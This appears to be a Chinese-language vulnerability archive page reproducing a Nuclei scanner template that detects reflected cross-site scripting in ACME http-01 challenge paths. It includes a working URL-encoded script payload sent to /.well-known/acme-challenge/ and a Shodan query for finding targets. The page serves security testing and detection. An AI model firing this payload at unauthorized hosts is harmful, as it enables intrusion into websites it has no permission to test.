---
title: 'acme-challenge-path-xss: ACME Challenge Path - Reflected Cross-Site Scripting'
cve: ''
severity: 低危
type: ''
vendor: ''
product: ACME Challenge Path
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/acme-challenge-path-xss.yaml
biupoc_url: https://poc.biu.life/ti/VgCmmStL9kbXa_nlEdp4qZUweFj9Wj4HUv_LaZcWfI4NHWL-mM3PPyWtkZ-FFojUOkobPPnyQ7Q9sK6dl4l29VZ_o2Rg4R1dnBIbKxv19w6gCmOCfxkDwj_bjerc
references:
- https://pentest-tools.com/vulnerabilities-exploits/acme-challenge-path-reflected-cross-site-scripting_28487
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/acme-challenge-path-xss.yaml
- https://labs.detectify.com/security-guidance/xss-using-quirky-implementations-of-acme-http-01/
- https://community.letsencrypt.org/t/xss-via-acme-implementations/72295
- https://s4e.io/tools/acme-challenge-path-reflected-xss-scanner
- https://www.acunetix.com/vulnerabilities/web/cross-site-scripting-in-http-01-acme-challenge-implementation/
- https://community.letsencrypt.org/t/is-well-known-acme-challenge-an-xss-risk/68349
---

# acme-challenge-path-xss: ACME Challenge Path - Reflected Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VgCmmStL9kbXa_nlEdp4qZUweFj9Wj4HUv_LaZcWfI4NHWL-mM3PPyWtkZ-FFojUOkobPPnyQ7Q9sK6dl4l29VZ_o2Rg4R1dnBIbKxv19w6gCmOCfxkDwj_bjerc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：ACME Challenge Path
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detects XSS vulnerabilities in ACME http-01 challenge implementations where hosting providers reflect the challenge key from the URL without proper sanitization

## PoC

```yaml
id: acme-challenge-path-xss

info:
  name: ACME Challenge Path - Reflected Cross-Site Scripting
  author: pussycat0x
  severity: low
  description: |
    Detects XSS vulnerabilities in ACME http-01 challenge implementations where hosting providers reflect the challenge key from the URL without proper sanitization
  reference:
    - https://labs.detectify.com/security-guidance/xss-using-quirky-implementations-of-acme-http-01/
    - https://www.acunetix.com/vulnerabilities/web/cross-site-scripting-in-http-01-acme-challenge-implementation/
  classification:
    cwe-id: CWE-80
  metadata:
    shodan-query: html:"acme-challenge"
  tags: xss,acme,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/.well-known/acme-challenge/%3C%3fxml%20version=%221.0%22%3f%3E%3Cx:script%20xmlns:x=%22http://www.w3.org/1999/xhtml%22%3Ealert%28document.domain%26%23x29%3B%3C/x:script%3E"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "<script>alert(document.domain)</script>")'
        condition: and
# digest: 4b0a00483046022100ecd37df29ea4514944ce624ca57b347014f55b86a9664b0e6a9416586de9e824022100b141263f1358d891076f7d2812848e80906ec618ab18ee1f633231b1be6f4fe3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_acme-challenge-path-xss-acme-challenge-path-reflected-cross-site-scripting.yaml`](../../pocs/2026/2026_acme-challenge-path-xss-acme-challenge-path-reflected-cross-site-scripting.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/acme-challenge-path-reflected-cross-site-scripting_28487
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/acme-challenge-path-xss.yaml
- https://labs.detectify.com/security-guidance/xss-using-quirky-implementations-of-acme-http-01/
- https://community.letsencrypt.org/t/xss-via-acme-implementations/72295
- https://s4e.io/tools/acme-challenge-path-reflected-xss-scanner
- https://www.acunetix.com/vulnerabilities/web/cross-site-scripting-in-http-01-acme-challenge-implementation/
- https://community.letsencrypt.org/t/is-well-known-acme-challenge-an-xss-risk/68349
